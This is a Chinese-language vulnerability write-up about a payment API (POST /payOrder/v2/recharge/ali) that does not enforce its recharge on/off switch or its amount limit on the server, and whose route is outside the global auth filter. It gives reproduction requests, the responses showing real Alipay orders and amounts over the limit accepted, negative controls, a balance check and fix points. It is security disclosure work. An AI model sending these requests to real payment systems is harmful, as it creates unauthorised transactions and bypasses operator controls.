# 业务逻辑缺陷：充值开关 enable_recharge=0 与 max_recharge_amount 限额仅在前端（配置表）生效

## 结论
`POST /payOrder/v2/recharge/ali` 服务端不读取 `enable_recharge` / `max_recharge_amount` 两个配置项：
- 运营已把充值关闭（enable_recharge=0），任意普通登录用户仍能拿到真实支付宝预下单 scheme；
- 配置的单次上限 5000 不生效，amount=5001 / 50000 均成功（服务端仅在 50000 处硬拦）；
- 该路由也不在全局 401 过滤器内（无 token 返回 500 参数错误而非 401 页）。
本次未造成余额自增（userBalance.balance 全程 0）——影响面是「已关闭的充值入口对任意登录用户可用 + 限额策略可绕过」，不是直接刷余额。

## 前置条件
- 目标可达（Spring Boot，全局鉴权过滤器 + /sysConfig/get 白名单）。
- 任一普通用户 Bearer accessToken（admin=false；实测未实名 authStatus=NOT_AUTH 亦可，无需绑卡/实名）。
- curl 需 `--http1.1`；本机有代理时加 `--noproxy '*'`，否则可能拿到代理页/改源 IP 造成假阴性。
- 请求形态取自线上生产包 chunk 原文（参数名不要猜）。

## 复现步骤

### 0) 读配置，确认开关状态
```
GET https://<TARGET>/sysConfig/get/min_recharge_amount,max_recharge_amount,enable_recharge,enable_withdraw
```
回显：
```json
{"min_recharge_amount":{"value":"100"},"max_recharge_amount":{"value":"5000"},
 "enable_recharge":{"value":"0"},"enable_withdraw":{"value":"1"}}
```
`enable_recharge=0` 即「充值已关闭」。

### 1) 关闭状态下下单（普通用户 token）
```
POST https://<TARGET>/payOrder/v2/recharge/ali
Authorization: Bearer <USER_TOKEN>
Content-Type: application/x-www-form-urlencoded

amount=100
```
响应：`HTTP 200`，`text/plain`，响应头 `x-uid: <uid>`，body：
```
alipays://platformapi/startapp?saId=10000007&qrcode=https://qr.alipay.com/bax05735yvjvjpkwfv...<省略>
```

### 2) 同参数再发一次 —— QR 必须不同
同一 token、同一 amount=100 再发：
```
alipays://platformapi/startapp?saId=10000007&qrcode=https://qr.alipay.com/bax002254cyzxrsuxgxd5...
```
每次 qrcode 尾段不同 → 每笔都在支付宝侧新建了真实交易，不是静态测试桩。

### 3) 限额绕过
```
amount=5001   → 200  qrcode=https://qr.alipay.com/bax08279ubxmjx8uhmm0258b...
amount=50000  → 200  qrcode=https://qr.alipay.com/bax05553ywuw0pfyqqxk25c1...
```
配置上限为 5000，实际 5001/50000 均下单成功。

### 4) 负向对照（证明请求确实进入真实下单逻辑）
```
amount=1        → 500 {"code":-1,"error":"充值金额不能小于100"}
amount=0        → 500 {"code":-1,"error":"充值金额不能小于100"}
amount=100000   → 500 {"code":-1,"error":"充值金额不能大于50000"}
amount=100.0001 → 500 金额格式错误
```

### 5) 鉴权口径对照（该路由不在 401 过滤器内）
```
POST /payOrder/v2/recharge/ali  (无 Authorization, amount=100)
  → HTTP 500 / 864B 静态 500.png 页，无 x-uid
GET  /user/my                   (无 Authorization)
  → HTTP 401 / 845B 静态 401.png
POST /payOrder/v2/recharge/ali  (无 Authorization、空体)
  → 500 "Required request parameter 'amount' for method parameter type BigDecimal is not present"
```
说明参数绑定先生效、鉴权过滤器未覆盖该路径。

### 6) 入账对账（必做）
请求前后用同一 token：
```
GET https://<TARGET>/userBalance/my
→ {"userId":"<uid>","balance":0,...}
```
余额不变 → 只能定性为「真实充值单可创建 / 限额可绕过」，不能写成「余额已自增」。

## 判据速查
| 现象 | 判定 |
|---|---|
| enable_recharge=0 且下单 200 + alipays://…qrcode=… | 开关未在服务端生效 |
| 同参数两次 qrcode 不同 | 每笔为真实新交易，非静态桩 |
| amount > max_recharge_amount 仍 200 | 限额未在服务端生效 |
| 无 token 返回 500 而非 401 | 该路由未纳入全局鉴权过滤器 |
| userBalance 前后均为 0 | 未入账，禁止写成「充值成功到账」 |

## 修复要点
下单入口必须服务端读取 `enable_recharge` 做硬拦截、按 `max_recharge_amount` 校验金额（且该二次校验不能只依赖前端），并把 `/payOrder/**` 纳入统一鉴权过滤器；配置项应做缓存失效/变更推送，避免前端读到的开关与后端实际行为脱节。

## 原始报文
落盘于任务产物目录（h__payOrder_v2_recharge_ali_*.txt 等）。